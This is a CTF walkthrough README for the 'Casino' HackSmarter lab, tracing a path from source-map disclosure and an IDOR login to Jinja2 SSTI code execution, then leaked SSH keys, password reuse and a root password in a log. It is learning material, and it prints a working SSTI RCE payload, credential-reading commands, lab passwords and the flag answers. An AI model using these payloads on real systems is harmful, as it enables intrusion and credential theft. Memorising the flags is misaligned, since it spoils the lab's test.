<div align="center">

<img src="assets/casino-hero.gif" alt="Casino exploitation demo: source-map IDOR to guest login, Jinja2 SSTI RCE, george to david to root" width="920"/>

# Casino — HackSmarter Labs Walkthrough

**Wifi captive portal · Source-map IDOR → guest login → Jinja2 SSTI RCE → `george` → `david` (adm) → root**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-7c3aed?style=for-the-badge)](https://www.hacksmarter.org/)
[![Difficulty](https://img.shields.io/badge/DIFFICULTY-Medium-f59e0b?style=for-the-badge)](#)
[![Category](https://img.shields.io/badge/CATEGORY-Web%20%C2%B7%20SSTI%20%C2%B7%20Linux-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-ROOTED-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** `10.1.66.164` · **Container:** `06649600ceb2`  
**Date:** 2026-12-19 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Casino_Walkthrough.txt) · [🧭 Step-by-Step Guide](Guide.md) · [✅ Answers](answers.txt) · [🗂 Evidence](evidence/)

</div>

---

## 🏆 Answers at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the user flag?** | `HSM{g30rg3_n33ds_b3tt3r_ssh_k3y_p3rms}` | `/home/george/user.txt` read via Jinja2 SSTI RCE |
| **What is the root flag?** | `HSM{r3s0rt_w1f1_c0mpete_syst3m_pwn3d!}` | `/root/root.txt` as root after `david` → `su - root` |

---

## 🗺️ Attack Path

```mermaid
flowchart LR
    A["Only portal IP<br/>10.1.66.164"] --> B["nmap<br/>22 · 80 · 2222"]
    B --> C["app.min.js.map<br/>source-map disclosure"]
    C --> D["GET /api/v1/rooms/status<br/>IDOR: room 105 = Smith"]
    D --> E["POST /login<br/>guest session"]
    E --> F["/profile display_name<br/>Jinja2 SSTI"]
    F --> G["SSTI RCE<br/>www-data"]
    G --> H["user.txt + .bash_history<br/>david password + george id_rsa"]
    H --> I["SSH george :2222<br/>su david"]
    I --> J["david in adm group<br/>/var/log/provisioning.log"]
    J --> K["plaintext root credential<br/>su - root"]
    K --> L["ROOT<br/>root.txt"]
```

```text
no credentials, only http://10.1.66.164
  ──▶ nmap -p-: 22/SSH (Ubuntu), 80/HTTP (Flask), 2222/SSH (Debian)
  ──▶ /static/js/app.min.js -> sourceMappingURL=app.min.js.map
  ──▶ source map exposes src/api/roomVerification.js
  ──▶ GET /api/v1/rooms/status?status=occupied   (unauthenticated IDOR)
  ──▶ room 105 + guest Smith  ->  POST /login  ->  session  ->  /dashboard
  ──▶ /profile display_name: {{7*7}}=49, {{7*'7'}}=7777777  (Jinja2)
  ──▶ request.application...os.popen('id')  ->  uid=33(www-data)
  ──▶ /home/george/user.txt + .bash_history + readable .ssh/id_rsa
  ──▶ george SSH on :2222 -> su david (DavidPass2026!#)
  ──▶ david is in adm -> cat /var/log/provisioning.log
  ──▶ root sync credential R3s0rt_Sup3r_S3cr3t_R00t_2026!
  ──▶ su - root -> uid=0(root) -> /root/root.txt
```

---

## 📸 Screenshot Walkthrough

> Screenshots are rendered from the actual command output saved under [`evidence/`](evidence/).

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/01-recon.png" alt="Nmap full TCP scan showing SSH on 22 and 2222 and HTTP on 80"/>
      <br/><sub><b>01 · Recon</b> — full TCP scan finds SSH on 22, Flask HTTP on 80 and a second SSH daemon on 2222.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/02-js-sourcemap.png" alt="app.min.js source map exposing the room status API endpoint"/>
      <br/><sub><b>02 · JS source map</b> — <code>app.min.js</code> points to a public source map that exposes the room-status API.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/03-login-idor.png" alt="IDOR room list provides room 105 Smith to log into the guest dashboard"/>
      <br/><sub><b>03 · IDOR login</b> — the unauthenticated API leaks room/name pairs; <code>105</code> + <code>Smith</code> opens the dashboard.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/04-ssti-rce.png" alt="Jinja2 SSTI in profile display_name evaluates to 49 and 7777777 and gives www-data RCE"/>
      <br/><sub><b>04 · SSTI → RCE</b> — <code>/profile</code> renders Jinja2; the builtins/request payload executes commands as <code>www-data</code>.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/05-user-flag.png" alt="User flag and george bash history with david password and SSH private key path"/>
      <br/><sub><b>05 · User flag + history leak</b> — <code>/home/george/user.txt</code> and <code>.bash_history</code> leak david's password; the SSH key enables george login.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/06-david-adm-logs.png" alt="david is in adm group and provisioning.log leaks root credential"/>
      <br/><sub><b>06 · david + adm logs</b> — password reuse gives <code>david</code>; <code>adm</code> can read <code>/var/log/provisioning.log</code>, which leaks the root password.</sub>
    </td>
  </tr>
  <tr>
    <td colspan="2" align="center" valign="top">
      <img src="assets/screenshots/07-root-flag.png" alt="su root proof showing uid=0 and root flag"/>
      <br/><sub><b>07 · Root</b> — <code>su - root</code> returns <code>uid=0(root)</code> and the root flag; exploitation was read-only.</sub>
    </td>
  </tr>
</table>

---

## 🧩 Key Vulnerabilities

| # | Finding | Impact |
| :---: | :--- | :--- |
| 1 | Production JavaScript source map publicly served | Leaks internal API route `/api/v1/rooms/status` |
| 2 | IDOR / missing auth on room-status API | Reveals all occupied rooms and guest surnames |
| 3 | Weak guest auth: room number + surname | Leaked pair `105` / `Smith` logs into the portal |
| 4 | Jinja2 SSTI in `/profile` `display_name` | Remote code execution as `www-data` |
| 5 | Readable `/home/george/.bash_history` and `.ssh/id_rsa` | Leaks david's password and george's SSH key |
| 6 | Password reuse for `david` system account | Pivot from george to david (`adm` group) |
| 7 | `adm` can read `/var/log/provisioning.log` | Exposes plaintext root credential |
| 8 | Root password stored in provisioning log | `su - root` → full root compromise |

---

## ⚡ Hero Commands

```bash
# 1. Recon
nmap -Pn -p- -T4 --open 10.1.66.164
nmap -Pn -sV -sC -p22,80,2222 10.1.66.164

# 2. Source-map disclosure + IDOR
curl -s http://10.1.66.164/static/js/app.min.js
curl -s http://10.1.66.164/static/js/app.min.js.map
curl -s 'http://10.1.66.164/api/v1/rooms/status?status=occupied'

# 3. Guest login with leaked room/name
curl -i -c cookies.txt -X POST \
  -d 'room_number=105&last_name=Smith' http://10.1.66.164/login

# 4. Confirm Jinja2 SSTI
# display_name={{7*7}}          -> 49
# display_name={{7*'7'}}        -> 7777777

# 5. RCE as www-data
# display_name={{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# 6. Read user flag + leaked david password via SSTI
# os.popen('cat /home/george/user.txt').read()
# os.popen('cat /home/george/.bash_history').read()

# 7. George SSH (port 2222) -> david -> protected logs
ssh -i george_id_rsa -p 2222 george@10.1.66.164
# su - david                       (DavidPass2026!#)
# cat /var/log/provisioning.log    (root credential)

# 8. Root
# su - root -c 'id; cat /root/root.txt'
```

---

## 📂 Repository Structure

```text
Casino-HackSmarter-Labs-Walkthrough/
├── README.md                  ← animated overview + screenshots
├── Guide.md                   ← detailed step-by-step teaching guide
├── Casino_Walkthrough.txt     ← plain-text engagement notes and evidence index
├── answers.txt                ← clean question → answer mapping
├── assets/
│   ├── casino-hero.gif        ← animated attack-chain hero
│   └── screenshots/           ← 7 terminal-style evidence renders
└── evidence/                  ← raw nmap, API, SSTI, SSH, root proof logs
```

| File | Description |
| :--- | :--- |
| [`Casino_Walkthrough.txt`](Casino_Walkthrough.txt) | Full engagement notes: commands, outputs, dead ends and cleanup |
| [`Guide.md`](Guide.md) | Step-by-step teaching guide for every phase |
| [`answers.txt`](answers.txt) | Question → answer mapping with exact sources |
| [`assets/casino-hero.gif`](assets/casino-hero.gif) | Animated overview of the exploit chain |
| [`assets/screenshots/`](assets/screenshots/) | Rendered terminal evidence for each stage |
| [`evidence/`](evidence/) | Raw scan output, API response, SSTI tests, root proof |

---

## 🧹 Cleanup

- Exploitation was **read-only**: no files, accounts, keys, services or
  configurations were modified on the target.
- No reverse shell was spawned; command execution used the existing web/RCE
  channel and SSH.
- The extracted private SSH key and unredacted loot are kept outside the
  public repository; the public evidence copy is redacted.

---

## ⚠️ Disclaimer

This walkthrough documents an **authorized CTF lab environment**. Do not test
these techniques against systems without explicit written permission.
